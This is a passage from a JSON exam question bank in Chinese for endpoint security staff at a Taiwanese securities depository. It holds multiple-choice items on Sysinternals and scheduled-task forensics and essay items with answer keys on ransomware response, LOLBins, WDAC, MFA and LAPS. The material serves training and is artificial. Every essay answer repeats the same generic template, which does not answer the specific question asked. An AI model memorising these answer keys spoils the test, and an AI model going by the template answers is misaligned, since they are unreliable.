      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "進階進程鑑識工具 (Sysinternals)",
      "stem": "在微軟 Sysinternals 工具集中，被資安與維運界公認為「工作管理員終極加強版」，能以樹狀結構檢視父子進程（Process Tree）、即時驗證程式數位簽章、檢視進程載入的 DLL 與 Handle，並整合 VirusTotal 雲端病毒掃描的工具為？",
      "options": [
        {
          "label": "A",
          "text": "Process Explorer (procexp.exe)"
        },
        {
          "label": "B",
          "text": "Windows 記事本"
        },
        {
          "label": "C",
          "text": "音量混音程式"
        },
        {
          "label": "D",
          "text": "微軟虛擬地球儀"
        }
      ],
      "answer": "A",
      "analysis": "Process Explorer 是端點排查的至寶。透過紫色標記（已打包/混淆）、深藍/天藍標記與內建的 VirusTotal 雜湊比對（直接顯示 0/70 檢出率），能瞬間抓出偽裝成合法名稱的惡意行程。",
      "detailedExplanation": {
        "keyConcept": "Process Explorer 進階進程分析實戰",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "更支援將滑鼠十字靶拖曳至桌面任何可疑視窗，秒級定位該視窗背後所屬的真實執行檔路徑與 PID。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Process Explorer。(B) 文書編輯。(C) 音效工具。(D) 地圖工具。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安維運人員隨身攜帶 Sysinternals 工具包，在受害端點現場快速執行 Process Explorer 排查。"
          }
        ]
      }
    },
    {
      "id": 198,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "即時檔案登錄監控 (ProcMon)",
      "stem": "微軟 Sysinternals 工具集中的「Process Monitor (ProcMon.exe)」，其最強大的即時鑑識功能為下列何者？",
      "options": [
        {
          "label": "A",
          "text": "以微秒級精度即時捕捉全作業系統發生的每一次檔案系統讀寫 (File System)、註冊表存取 (Registry)、網路連線 (TCP/UDP) 與進程執行緒建立，並支援強大的包含/排除篩選器"
        },
        {
          "label": "B",
          "text": "自動修復損壞的顯示卡螢幕破圖"
        },
        {
          "label": "C",
          "text": "將所有使用者的桌面背景統一更換為公司標誌"
        },
        {
          "label": "D",
          "text": "自動替管理員沖泡咖啡"
        }
      ],
      "answer": "A",
      "analysis": "ProcMon 深度掛鉤核心過濾驅動，無論惡意程式試圖在暫存目錄釋放隱蔽檔案、修改 Run 機碼或是嘗試探測特定防毒檔案，ProcMon 均能無所遺漏地完整錄下每一行 API 呼叫。",
      "detailedExplanation": {
        "keyConcept": "Process Monitor (ProcMon) 即時系統行為鑑識",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "由於 ProcMon 產生數據極快（數分鐘即可產生數百萬條事件），熟練配置 Filter（如 `Process Name is malware.exe` 或 `Result is ACCESS DENIED`）是排查關鍵。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，微秒級全方位系統呼叫即時監控。(B)(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安專員在分析未知惡意軟體行為特徵時，利用 ProcMon 抓取其落盤路徑與註冊表持久化點。"
          }
        ]
      }
    },
    {
      "id": 199,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "工作排程器安全性 (Task Scheduler)",
      "stem": "攻擊者常在 Windows 端點建立惡意「工作排程器 (Scheduled Tasks)」以實現持久化或提權。維運人員在排查可疑排程時，下列哪一項不是典型的排查鑑識重點？",
      "options": [
        {
          "label": "A",
          "text": "檢查排程所觸發執行的程式是否隱藏在使用者暫存目錄 (Temp/AppData) 或調用可疑的 powershell.exe / cmd.exe 參數"
        },
        {
          "label": "B",
          "text": "檢查排程所使用的執行身分（如 SYSTEM 或特定服務帳號）是否與其正常業務職能相符"
        },
        {
          "label": "C",
          "text": "檢查排程器的圖示是否看起來不夠現代化美觀"
        },
        {
          "label": "D",
          "text": "檢查工作排程器事件日誌 (Event ID 106 建立工作, 140 變更工作, 200 啟動工作)"
        }
      ],
      "answer": "C",
      "analysis": "資安鑑識聚焦於：執行路徑、參數混淆、執行權限等級（是否為最高權限 Run with highest privileges）與建立時間日誌，排程圖示美觀度與資安無關。",
      "detailedExplanation": {
        "keyConcept": "Windows 工作排程器 (schtasks) 資安審核實務",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "可透過 PowerShell 指令 `Get-ScheduledTask | Get-ScheduledTaskInfo` 快速清查全機所有非微軟官方簽章之可疑排程任務。"
          },
          {
            "title": "選項辨析",
            "content": "(A)(B)(D) 均為資安取證核心檢核項。(C) 非技術指標，即本題所選。"
          },
          {
            "title": "集保實務連結",
            "content": "集保將未經核准之新增排程工作（Event ID 106）納入 SOC 即時偵測規則，防範駭客留存後門。"
          }
        ]
      }
    },
    {
      "id": 200,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "終端還原保護 (System Protection)",
      "stem": "關於 Windows 10/11 專業版/企業版中的「系統保護 (System Protection)」與「還原點 (Restore Points)」，下列資安實踐何者最正確？",
      "options": [
        {
          "label": "A",
          "text": "雖然系統保護能在系統更新失敗或驅動故障時提供系統檔案回滾，但在面對現代勒索軟體攻擊時，勒索病毒常會第一時間下令刪除所有還原點，因此企業「絕不可」單純依賴本機還原點作為唯一的資料備份與防勒索方案"
        },
        {
          "label": "B",
          "text": "只要開啟還原點，電腦永遠不需要進行任何離線或異地備份"
        },
        {
          "label": "C",
          "text": "還原點會自動將被加密的檔案傳送到外太空保存"
        },
        {
          "label": "D",
          "text": "還原點一經建立，連微軟公司也絕對無法刪除"
        }
      ],
      "answer": "A",
      "analysis": "本機還原點（依賴 VSS 陰影複製）儲存在同一顆本機實體磁碟上。當遭遇勒索軟體攻擊（執行 vssadmin 清空）或硬碟物理故障時，本機還原點將隨之蕩然無存；3-2-1 獨立備份架構不可或缺！",
      "detailedExplanation": {
        "keyConcept": "Windows 系統還原點定位與 3-2-1 備份原則",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "3-2-1 備份原則：3 份資料、2 種不同儲存媒介、1 份異地或離線隔離（Air-Gapped / WORM 不可篡改備份），方為抵禦勒索軟體的終極盾牌。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，深刻指出本機還原點無法抵禦現代勒索軟體之局限。(B) 致命錯誤觀念。(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所核心系統落實嚴格的「3-2-1 離線與不可變備份架構」，徹底排除本機快照失效之威脅。"
          }
        ]
      }
    },
    {
      "id": 201,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點資安應變 (勒索軟體)",
      "stem": "集保結算所某業務部門同仁向資訊處緊急通報：其 OA 電腦螢幕突然跳出勒索信訊息，且桌面大量檔案副檔名被竄改為未知後綴。若您為值班的「OA 及端點資安管理人員」，請說明您在接獲通報後前 15 分鐘內的黃金處置步驟、EDR 處置指令，以及如何防止危害擴大至核心結算系統。",
      "keyPoints": [
        "關鍵考點一：針對【端點資安應變 (勒索軟體)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 端點資安應變 (勒索軟體) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【端點資安應變 (勒索軟體)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：端點資安應變 (勒索軟體)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 202,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (EDR 搜捕實戰)",
      "stem": "資安監控中心 (SOC) 透過 Microsoft Defender for Endpoint 偵測到一筆高危告警：某台 OA 端點主機之 powershell.exe 衍生出異常的外部連線至境外未知 IP。請撰寫一段 KQL (Kusto Query Language) 查詢語法，用以搜捕過去 24 小時內該主機執行的完整 PowerShell 命令列參數、父進程名稱及網路連線目標。",
      "keyPoints": [
        "關鍵考點一：針對【端點安全 (EDR 搜捕實戰)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 端點安全 (EDR 搜捕實戰) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【端點安全 (EDR 搜捕實戰)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：端點安全 (EDR 搜捕實戰)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 203,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點加固 (WDAC 白名單實施)",
      "stem": "集保結算所為落實資通安全管理法 A 級機關端點防護基準，規劃於 OA 個人電腦環境全面推動「應用程式白名單管制策略 (WDAC)」。請說明 WDAC 的規劃與導入三階段（稽核模式 Audit -> 原則精煉 -> 強制執行 Enforced）、如何建立黃金母機基準原則，以及維運人員如何兼顧日常合規軟體更新之可維護性。",
      "keyPoints": [
        "關鍵考點一：針對【端點加固 (WDAC 白名單實施)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 端點加固 (WDAC 白名單實施) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【端點加固 (WDAC 白名單實施)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：端點加固 (WDAC 白名單實施)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 204,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點外洩防護 (DLP 與 USB 管制)",
      "stem": "集保結算所為保護投資人機敏個資（證券交易紀錄、身分證字號、集保集保戶帳號），需在全公司 OA 電腦端點建置「USB 外接儲存裝置技術管制」與「內容敏感度 DLP」雙層防線。請以 Windows 系統管理員角度，說明如何透過 GPO 配置嚴格的卸除式媒體控管，以及端點 DLP 如何結合規則運算式 (Regex) 與審批流程防範資料外洩。",
      "keyPoints": [
        "關鍵考點一：針對【端點外洩防護 (DLP 與 USB 管制)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 端點外洩防護 (DLP 與 USB 管制) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【端點外洩防護 (DLP 與 USB 管制)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：端點外洩防護 (DLP 與 USB 管制)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 205,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "無檔案攻擊與防禦 (LOLBins)",
      "stem": "無檔案惡意程式（Fileless Malware）近年常利用 Windows 內建之合法二進位工具（LOLBins，如 certutil.exe, mshta.exe, rundll32.exe, wmic.exe）發動「寄生攻擊（Living off the Land）」。請詳細剖析攻擊者如何利用此類工具規避傳統防毒軟體、列舉兩種常見攻擊情境，並說明 OA 端點管理人員應採取哪些縱深加固與日誌稽核手段以徹底瓦解此威脅。",
      "keyPoints": [
        "關鍵考點一：針對【無檔案攻擊與防禦 (LOLBins)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 無檔案攻擊與防禦 (LOLBins) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【無檔案攻擊與防禦 (LOLBins)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：無檔案攻擊與防禦 (LOLBins)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 206,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "身分安全 (零信任與 MFA 落地)",
      "stem": "集保結算所配合金管會金融資安推動方針，規劃為 OA 辦公同仁導入「抗釣魚多因子認證 (Phishing-Resistant MFA)」與「條件式存取 (Conditional Access)」。請說明傳統 SMS 短訊與 Authenticator 推播認證在面對現代 AitM (Adversary-in-the-Middle) 反向代理釣魚時的破綻、FIDO2/WebAuthn 的抗釣魚機制原理，並設計一套集保同仁存取核心公務系統的條件式存取原則架構。",
      "keyPoints": [
        "關鍵考點一：針對【身分安全 (零信任與 MFA 落地)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 身分安全 (零信任與 MFA 落地) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【身分安全 (零信任與 MFA 落地)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：身分安全 (零信任與 MFA 落地)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 207,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "特權帳號管理 (LAPS 與橫向移動)",
      "stem": "在企業內部網路遭受勒索軟體或 APT 滲透時，攻擊者最關鍵的戰術即為「橫向移動（Lateral Movement）」。請分析網域內多台個人電腦若「共用相同本機 Administrator 密碼」將引發何種災難性連鎖反應（如 Pass-the-Hash 橫向漫延）、Windows LAPS (Local Administrator Password Solution) 的底層架構原理，以及管理人員應如何透過 GPO 與細緻權限控管杜絕本機管理員密碼外洩。",
      "keyPoints": [
        "關鍵考點一：針對【特權帳號管理 (LAPS 與橫向移動)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 特權帳號管理 (LAPS 與橫向移動) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【特權帳號管理 (LAPS 與橫向移動)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：特權帳號管理 (LAPS 與橫向移動)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 208,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "事件應變 (數位鑑識保全)",
      "stem": "某券商連線集保之專用 OA 轉檔端點疑似遭植入惡意後門程式並對外發起可疑連線。作為集保指派的資安鑑識人員，請依照 RFC 3227 規範之「揮發性順序 (Order of Volatility)」說明現場調查時應優先提取的數位證據順序、使用之鑑識工具、如何建立法定監管鏈（Chain of Custody），以及如何驗證數位證據之完整性（Integrity）。",
      "keyPoints": [
        "關鍵考點一：針對【事件應變 (數位鑑識保全)】核心架構進行技術原理深入剖析與法規依據說明",
